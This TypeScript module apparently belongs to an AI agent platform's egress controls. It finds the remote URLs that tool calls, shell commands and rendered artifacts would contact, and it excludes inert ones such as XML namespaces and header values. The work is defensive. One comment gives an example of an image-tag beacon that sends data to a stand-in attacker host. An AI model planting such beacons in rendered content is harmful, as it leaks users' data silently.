/**
 * Which remote destinations one tool call names: its URL arguments, the URLs a
 * shell command or rendered content carries, and the ones that are inert.
 */

import { parseNormalizedToolArguments } from "../dialect/tool-arg-normalize.js";
import { extractWritePathsFromArgs, resolveToolCallEffects } from "../../tools/tool-effects.js";
import { browserNavigationUrls } from "./browser-call-facts.js";
import { isArtifactLibraryHost } from "../../tools/artifact/artifact-network-policy.js";
import { schemelessSinkUrls } from "./shell-sink-hosts.js";
import { noteSuppressedError } from "../../utils/unknown-error.js";
import { trimTrailing } from "../../utils/char-trim.js";

/** Tools whose arguments name a remote destination directly. */
const URL_ARGUMENT_TOOLS = new Set([
  "web_fetch",
  "web_collect",
  "web_scrape",
  "web_monitor",
  "download_file",
  "workspace_browser_verify"
]);

/**
 * Content a client RENDERS (HTML artifacts, widgets, dashboards, markdown
 * previews, notebooks): every remote URL in it is a request the viewer fires on
 * open — an `<img src="https://attacker/?d=…">` is a zero-click beacon.
 * Inline widgets are not files; every other renderer is a registry writer.
 */
const RENDERED_NON_FILE_TOOLS = new Set(["create_inline_widget"]);

const RENDERED_FILE_RE = /\.(?:html?|svg|md|markdown|mdx|js|mjs|css|ipynb)$/i;

/**
 * A file write whose content a client may render: the destination is a rendered
 * file type, or the handler resolves the destination itself (artifacts, Office
 * files) so the arguments cannot rule it out.
 */
function writesRenderedContent(toolName: string, argumentsJson: string): boolean {
  const effects = resolveToolCallEffects(toolName, argumentsJson);
  if (!effects?.writesFiles) return false;
  if (effects.pathArguments.length === 0) return true;
  return extractWritePathsFromArgs(toolName, parseNormalizedToolArguments(argumentsJson)).some(
    (value) => RENDERED_FILE_RE.test(value)
  );
}

const URL_RE = /\bhttps?:\/\/(?:\[[0-9a-f:.]+\][^\s<>"'`)\]}]*|[^\s<>"'`)\]}]+)/gi;

/**
 * XML namespace URIs are identifiers a browser never requests. Only these
 * exact strings, and only where a namespace is declared (`xmlns` /
 * `xmlns:*` attribute) or passed as the namespace argument of a DOM `*NS`
 * call, are exempt; the same host in an `href`, a `src` or a fetch, or an
 * `xmlns` naming anything else, stays a destination.
 */
const NAMESPACE_URI =
  "http:\\/\\/www\\.w3\\.org\\/(?:2000\\/svg|1999\\/xlink|1999\\/xhtml|1998\\/Math\\/MathML|2000\\/xmlns\\/|XML\\/1998\\/namespace)";

const NAMESPACE_DECLARATION_RE = new RegExp(
  `\\bxmlns(?::[\\w.-]+)?\\s*=\\s*\\\\*(["'])${NAMESPACE_URI}\\\\*\\1` +
    `|\\b(?:createElementNS|createAttributeNS|setAttributeNS|getAttributeNS|hasAttributeNS|removeAttributeNS)\\s*\\(\\s*\\\\*(["'\`])${NAMESPACE_URI}\\\\*\\2`,
  "g"
);

function withoutNamespaceUris(text: string): string {
  return text.replace(NAMESPACE_DECLARATION_RE, " ");
}

/** curl / wget options whose value travels as a request header: it names no request. */
const HEADER_OPTION = String.raw`(?<![\w-])(?:-A|-H|-U|--user-agent|--header|--referer)`;

const HEADER_VALUE = String.raw`(?:=|\s+)(?:\\?"[^"]*\\?"|\\?'[^']*\\?'|\S+)`;

const HEADER_OPTION_RE = new RegExp(HEADER_OPTION + HEADER_VALUE, "g");

const QUOTED_ASSIGNMENT_RE = /(?<![\w$])([A-Za-z_]\w*)=(\\?"[^"]*\\?"|\\?'[^']*\\?')/g;

/**
 * Shell text without the URLs that only ride in a header value — inline
 * (`-A "bot (+http://…)"`) or through a variable used nowhere else
 * (`UA="…"; curl -A "$UA"`). A variable that is also an operand stays a
 * destination.
 */
function withoutHeaderValueUrls(text: string): string {
  const withoutAssignments = text.replace(
    QUOTED_ASSIGNMENT_RE,
    (whole, name: string, value: string) => {
      if (!/\bhttps?:\/\//i.test(value)) return whole;
      const reference = String.raw`\$\{?${name}\}?`;
      const uses = text.match(new RegExp(reference, "g"))?.length ?? 0;
      const asHeader =
        text.match(new RegExp(HEADER_OPTION + String.raw`(?:=|\s+)\\?"?` + reference, "g"))
          ?.length ?? 0;
      return uses > 0 && uses === asHeader ? `${name}=""` : whole;
    }
  );
  return withoutAssignments.replace(HEADER_OPTION_RE, " ");
}

function normalizeUrl(raw: string): string {
  const trimmed = trimTrailing(raw, ".,;:!?");
  try {
    const url = new URL(trimmed);
    url.hash = "";
    return url.toString();
  } catch {
    return trimmed;
  }
}

export function extractUrlsFromText(text: string, max = 64): string[] {
  const urls: string[] = [];
  const seen = new Set<string>();
  for (const match of text.matchAll(URL_RE)) {
    const url = normalizeUrl(match[0]);
    if (seen.has(url)) continue;
    seen.add(url);
    urls.push(url);
    if (urls.length >= max) break;
  }
  return urls;
}

function collectStrings(value: unknown, out: string[], depth = 0): void {
  if (depth > 6 || out.length > 64) return;
  if (typeof value === "string") {
    out.push(value);
    return;
  }
  if (Array.isArray(value)) {
    for (const entry of value) collectStrings(entry, out, depth + 1);
    return;
  }
  if (value && typeof value === "object") {
    for (const entry of Object.values(value as Record<string, unknown>)) {
      collectStrings(entry, out, depth + 1);
    }
  }
}

/**
 * A template string whose host is one placeholder (`http://${lan.address}:${port}`) names no
 * destination: its value is set elsewhere, as in `"http://" + host`. A placeholder beside a name
 * (`https://${id}.example`) is one.
 */
const PLACEHOLDER_HOST_RE = /\bhttps?:\/\/\$\{[^{}]*\}(?=[:/?#`"'\s<]|\$\{|$)/gi;

function inertUrlsRemoved(text: string, shell: boolean): string {
  const withoutNamespaces = withoutNamespaceUris(text);
  return shell
    ? withoutHeaderValueUrls(withoutNamespaces)
    : withoutNamespaces.replace(PLACEHOLDER_HOST_RE, " ");
}

function isMcpTool(toolName: string): boolean {
  return toolName.startsWith("mcp_") || toolName.includes("__");
}

/** Remote destinations named by one tool call (empty for non-network tools). */
export function extractEgressUrls(
  toolName: string,
  argumentsJson: string,
  workspaceRoot?: string
): string[] {
  if (toolName === "browser") {
    return browserNavigationUrls(
      parseNormalizedToolArguments(argumentsJson || "{}"),
      workspaceRoot
    ).filter((url) => /^https?:/i.test(url));
  }
  const rendered =
    RENDERED_NON_FILE_TOOLS.has(toolName) || writesRenderedContent(toolName, argumentsJson);
  const shell = resolveToolCallEffects(toolName, argumentsJson)?.shellWrites === true;
  const networkCapable =
    rendered || URL_ARGUMENT_TOOLS.has(toolName) || shell || isMcpTool(toolName);
  if (!networkCapable) return [];
  let args: unknown;
  try {
    args = JSON.parse(argumentsJson);
  } catch {
    return extractUrlsFromText(inertUrlsRemoved(argumentsJson, shell));
  }
  const strings: string[] = [];
  collectStrings(args, strings);
  // Local models JSON-stringify arrays: `urls: "[\"https://…\"]"` still names URLs.
  const urls = extractUrlsFromText(inertUrlsRemoved(strings.join("\n"), shell));
  if (shell) urls.push(...strings.flatMap(schemelessSinkUrls));
  return rendered ? urls.filter((url) => !isArtifactLibraryHost(hostOf(url) ?? "")) : urls;
}

export function hostOf(url: string): string | null {
  try {
    return new URL(url).hostname.toLowerCase();
  } catch (error) {
    noteSuppressedError("egress-destinations.hostOf", error, "probe");
    return null;
  }
}
